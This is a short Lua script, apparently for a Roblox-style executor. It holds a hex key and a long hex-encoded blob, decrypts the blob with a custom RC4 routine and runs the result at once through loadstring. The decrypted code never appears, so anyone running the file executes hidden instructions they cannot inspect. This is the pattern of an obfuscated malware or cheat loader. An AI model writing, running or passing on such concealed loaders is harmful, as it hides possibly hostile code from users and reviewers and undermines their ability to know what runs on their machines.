--[[ ⚓ El Capitan on top ]]
local k="010401aeef63b1ea102d455269286742e001be7387fda9cd0fed30e6b9904b98"
local d="bb15300710c571e733f7a606d200849e559290b65bc85a5e0c4de298586ef5a75e274dadfc629aabe6c0df708930261782a378406130196c3d8df0f76207ab14c474797d1b33b18756a92f58eb5e4db653db926beff1b2971f0f495a1d48886ec47e7ff065bf21317ddbc7109d2561e4967052fa89cd436346ac380aa74c9ba6f149adb7637bd82353c507ee480e36ab279fcf7b36eaf8fdde521173202e2ba265a1c584ea8e65fe2128b7aefb991e74e7060be358870283b182f36d85492b5b8096257072298d2ab10d10e61bf53169701b80bf541c85f9ecb103672ece659ff916ef98d359e5aa58716d40c394a973f6a2d2045bec5bfea71f2e842acb8bf8986644823a56e25f1686b5bd91af768fef91051c25d84d6351345eb093801d254cbf02bdf2de16417fff93c3bf43eb89d68f7f6a1dc7d6baf14fbb7ae4ae1e044a0cc9fd1b1e7993f7491f2c8205c4b1b79800bf736622ef2f15e8e5c23de144ddf69290817038fe3ced25742a55ab2924eafd3918143307f49973ca5193802df6f8cae03153e13fcfe0c98c821153bc945cdc61fd4ba855ab2bd823446d638085d9dc8c36e9fcd573d913bb593bc721d997df23ed94ef09c4e2273cbd8c601f7a7cc7a2ea1b4e2bbebfe948ebde6f3e1ceef633070c9dd76e32a2ac2753639e8d28d2"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
